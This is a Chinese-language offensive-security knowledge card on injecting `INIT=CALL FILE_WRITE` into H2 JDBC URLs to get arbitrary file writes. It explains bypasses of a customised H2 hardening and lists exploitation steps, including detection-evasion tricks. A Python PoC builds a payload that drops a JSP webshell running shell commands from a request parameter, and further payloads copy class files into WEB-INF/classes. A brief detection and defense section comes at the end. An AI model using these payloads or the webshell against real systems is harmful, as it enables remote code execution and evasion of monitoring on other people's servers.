---
id: web-java-component-h2-init-call-file-write-arbitrary-write-hex-chunk
title: H2 JDBC URL INIT 单语句 CALL FILE_WRITE 任意文件写：定制加固只盯别名源码不命中内置函数；hex 分块 || 拼接 + 斜杠注释绕路径组件 255 字节限制，-- 注释吞掉尾部连接设置
type: scenario
domain: web
path: web/java/component
technique: h2-init-call-file-write-arbitrary-write
tags:
- java
- component
- h2
- jdbc-url
- init-injection
- file-write
- file-read
- sql-injection
- waf-evasion
- rce
cve: []
severity: high
confidence: high
status: draft
created: '2026-12-25'
updated: '2026-12-25'
url: /docs/web/java/component/web-java-component-h2-init-call-file-write-arbitrary-write-hex-chunk/
draft: false
kb_aliases:
- H2 INIT FILE_WRITE
- CALL FILE_WRITE 任意文件写
- H2 INIT 单语句任意写
- FILE_WRITE hex 分块
- '|| 拼接 hex'
- 斜杠注释绕路径长度
- INIT 注释吞设置
- H2 INIT 加固绕过
- H2 FILE_READ FILE_WRITE 复制
- jdbc:h2 INIT 写文件
---

## 一句话结论

可控 H2 JDBC URL 时，`INIT` 只能执行一条语句；在 `CREATE ALIAS ... AS $$Java 源码$$` 被驱动/加固拒绝、或无法编译 Java 的环境下，`INIT=CALL FILE_WRITE(X'<hex>', '<绝对路径>')--` 是一条单语句任意文件写：`FILE_WRITE` 是 H2 内置函数，无路径/后缀/大小限制，连接建立（如 `testConnection`）时即执行，无需后续交互。URL 末尾的 `--` 注释掉拼接时自动追加的 `;USER=sa;…` 与库名；大文件用 `X'..'||X'..'` 分块 + `/*q*/` 斜杠注释绕开单个路径组件 255 字节限制；`INIT` 内的分号需 `\;` 转义，但很多入口在上传/解析阶段就拒绝 `\;`，所以只能单语句。

## 原理

- **URL 解析**：H2 把 `jdbc:h2:<path>;A=1;B=2` 分号后的每一段当连接设置；`INIT` 在连接建立时执行一条 SQL。应用用 `String.format("%s:%s;%s", "jdbc:h2", path, "USER=sa;…")` 这类拼接时，只要可控串结尾带分号，后续内容就被解析成新设置。
- **为什么是 CALL FILE_WRITE**：
  - `FILE_WRITE(blob, path)` 是 H2 内置函数，把第一参数（字节串）写入第二参数路径并返回字节数；无路径限制、无后缀限制、无大小限制（`X'hex'` 直接给字节串）。
  - 以 URL 里的 `USER=sa`（管理员）连接，具备调用权限。
  - 连接建立即执行，无需第二条语句或后续请求。
- **单语句约束的判决实验**（定制 H2 上逐条实测）：

  | 约束 | 实测结论 |
  | --- | --- |
  | 多条语句需 `\;` 分隔 | 含 `\;` 的 name 在上传落盘阶段抛 `FileNotFoundException`，拿不到 id → 实际只能单语句 |
  | 同一 URL 放多个 `INIT=` | 驱动拒绝：`Duplicate property "INIT" 90066` |
  | 单引号 SQL 里的裸分号 | 设置串被截断，语句内不能带分号 → Java 方法体必带分号，源码形式 ALIAS 不可用 |
  | 只写 `CREATE ALIAS AS $$…$$` | 类只编译不初始化（JVM 惰性初始化），连接建立时没有执行 |
  | mv.db 预埋 ALIAS 靠打开重放 | 定制 parser 把单引号源码形式判成语法错误（`expected "character string"`） |
  | `CALL 别名()` | 方法调用会触发类初始化，但要求别名已存在，单次请求不可达 |
  | **`CALL FILE_WRITE(X'hex','绝对路径')`** | 单语句任意写，任意路径/后缀/大小，**最终形态** |

- **定制 H2 的加固覆盖缺口**（`h2-jdk8-0.1-SNAPSHOT.jar`，基线 2.2.224）：

  | 加固 | 拦截对象 | 为什么打不到 |
  | --- | --- | --- |
  | `Command.checkBeforeUpdate` | 语句同时含 `$$` 与 `java` | 载荷两个标记都不出现，调用的是内置函数 |
  | `RunScriptCommand.checkSql` | RUNSCRIPT 的文件白名单与别名正则 | CALL 与普通查询不经过 `checkSql` |
  | 定制 parser | 单引号源码形式的 `CREATE ALIAS` | 载荷只有一个 CALL 表达式，没有可拒的语法形态 |
  | `ExampleDBClassLoaderHandler.isInterceptAllowed` | 每个 `jdbc:h2:` URL 记 `The connection has been intercepted.` 并换加固驱动 | 不拦 INIT 里的 CALL |

- **URL 结构分解**：`jdbc:h2:<WEB-INF>/…/import_temp_dir/<name>;INIT=CALL FILE_WRITE(X'hex','/abs/path')--;USER=sa;MODE=MYSQL;…`
  - 第 1 段：文件路径（含可控目录名）；
  - 第 2 段：`;INIT=CALL FILE_WRITE(...)--`，`--` 注释吞掉自动追加的库名 `/appdata` 与尾部固定设置；
  - 第 3 段起：固定设置 `;USER=sa;…`。
- **大文件与路径组件长度**：单个路径组件不超过 255 字节；把 hex 切 20 字符块、块间用 `||/*q*/` 拼接——注释里的 `/` 切分路径组件，绕开单组件长度限制（实测组件最长 488 字节仍成功）。示例：`X'…'||/*q*/X'…'||/*q*/X'…'`。
- **读文件同理**：`FILE_READ('路径')` 读回字节，可与 `FILE_WRITE` 组合做「先落地、再复制到别处」（如把附件层写进 `WEB-INF/logs/v.txt` 的类字节复制到 `WEB-INF/classes/V.class`）。
- **同族**：`RUNSCRIPT`、`CREATE ALIAS`、`TRACE_LEVEL_*` 堆叠等 INIT 单语句路线见既有卡；本卡的差别是「不依赖 Java 源码编译/JS 引擎/出网，单条 CALL 内置函数完成任意写」，且在「定制加固 + 上传阶段拒绝 `\;`」的约束下是唯一可行形态。

## 触发条件

- 用户可控字符串被拼进 H2 JDBC URL（尤其 `jdbc:h2:<path>;…` 的 path 段），且可带分号。
- 连接以管理员（`sa`）建立（应用自己拼的 `USER=sa`）并有目标目录写权限。
- 连接会被实际建立（数据源测试、导入后 `testConnection`、监控模板等）。
- INIT 未被语义级过滤（只做关键字黑名单的加固拦不住 CALL 内置函数）。

## 利用步骤

1. 找拼接点：`String.format("%s:%s;%s", "jdbc:h2", userControlled, "USER=sa;…")` 之类；确认 `userControlled` 能带 `;`。
2. 构造 `x;INIT=CALL FILE_WRITE(X'<内容hex>', '<绝对路径>')--`；整串按外层上下文转义（JSON/URL）。
3. 触发连接建立；H2 执行 INIT，`FILE_WRITE` 落盘。
4. 大文件：hex 切块 `X'…'||/*q*/X'…'`，或先写小文件再用 `FILE_WRITE(FILE_READ(...), CONCAT(...))` 复制。
5. 验证：读回（`FILE_READ`）或通过落盘的 JSP/类/描述符触发执行。
6. 规避检测：全量 `\uXXXX`、hex 切块、`CONCAT + CHAR()` 拼后缀、小写 + 注释 + 路由段 `%69` 编码等。

## PoC

```python
# 生成单语句 FILE_WRITE 注入串（hex 分块 + 斜杠注释）
def file_write_init(content: bytes, target: str) -> str:
    h = content.hex().upper()
    chunks = [h[i:i + 20] for i in range(0, len(h), 20)]
    blob = "||/*q*/".join("X'" + c + "'" for c in chunks)
    return "x;INIT=CALL FILE_WRITE(" + blob + ",'" + target + "')--"

# 例：写 96 字节 JSP 到 ROOT webapp
jsp = b'<%=Runtime.getRuntime().exec(new String[]{"/bin/sh","-c",request.getParameter("c")}).waitFor()%>'
print(file_write_init(jsp, "/usr/local/tomcat/webapps/ROOT/pwn_fvs.jsp"))
```

```text
# 最终 URL 形态（以某报表平台复用包 props.name 为入口）
jdbc:h2:<WEB-INF>/assets/reuse/import_temp_dir/x;INIT=CALL FILE_WRITE(X'3C253D…','/usr/local/tomcat/webapps/ROOT/pwn_fvs.jsp')--;USER=sa;DEFAULT_LOCK_TIMEOUT=5000;MODE=MYSQL;…

# 复制（FILE_READ → FILE_WRITE，CONCAT 拼 classes 目录名）
x;INIT=CALL FILE_WRITE(FILE_READ('/…/WEB-INF/logs/v.txt'),CONCAT('/…/WEB-INF/cl','asses/V.class'))--
```

## 变体与关联

- **既有 H2 卡**：[[web-java-component-h2-init-single-statement-trace-stacked-alias-groovy]]（INIT 单语句的 RUNSCRIPT / CREATE ALIAS / JS 触发器 / TRACE_LEVEL 堆叠）、[[web-java-component-h2-sqli-file-read-file-write]]（FILE_READ/FILE_WRITE 作为 SQL 函数，union 场景）、[[web-java-component-h2-jdbc-url-filter-bypass-runscript]]（URL 转义绕关键字过滤）、[[web-java-component-h2-cve-2022-23221-forbid-creation-bypass-init-rce]]（FORBID_CREATION 绕过）。
- **应用场景**：[[web-java-component-reportserver-reuse-pack-tplpath-empty-h2-init-filewrite-jsp-rce]]（props.name → INIT → 写 JSP）、[[web-java-component-reportserver-template-class-attr-newinstance-h2-class-copy-rce]]（FILE_READ/FILE_WRITE 复制类文件）、[[web-java-component-tomcat-autodeploy-context-descriptor-webxml-jspinit-implant]]（三次 FILE_WRITE 写描述符/毒 web.xml/jspInit）。
- **同类旁路**：H2 `link_schema`、`driver` 类加载等其它原语见同目录 H2 卡。
- **检测思路**：语义（是否发生 `jdbc:h2:` 连接、是否执行 INIT、是否写敏感目录）而非关键字。

## 检测与防御

- **网络/请求侧**：`props`/参数解码后含 `;INIT=`、`FILE_WRITE`、`FILE_READ`、`CALL `、`X'0-9A-F{16,}'`、`||` 拼接的 `X'…'`、`CONCAT(`、`CHAR(`。
- **日志**：H2 连接日志（本场景 `The connection has been intercepted.` 每条连接一条，需与同窗口 INIT/CALL/FILE_WRITE 一起看）；数据库异常 `Duplicate property "INIT" 90066`。
- **主机**：`assets/reuse/import_temp_dir` 等临时目录残留名带分号/引号；WEB-INF 下新增文件。
- **防御**：不要让外部字符串进入 JDBC URL（用结构化参数/白名单）；若必须拼接，对 `;` 做转义或拒绝含分号的输入；对 H2 连接 URL 做语义校验（是否出现 INIT/TRACE_LEVEL 等连接设置）；把「任意文件写」当能力边界治理（目录白名单、只读挂载、最小权限账号），而不是只补关键字黑名单。
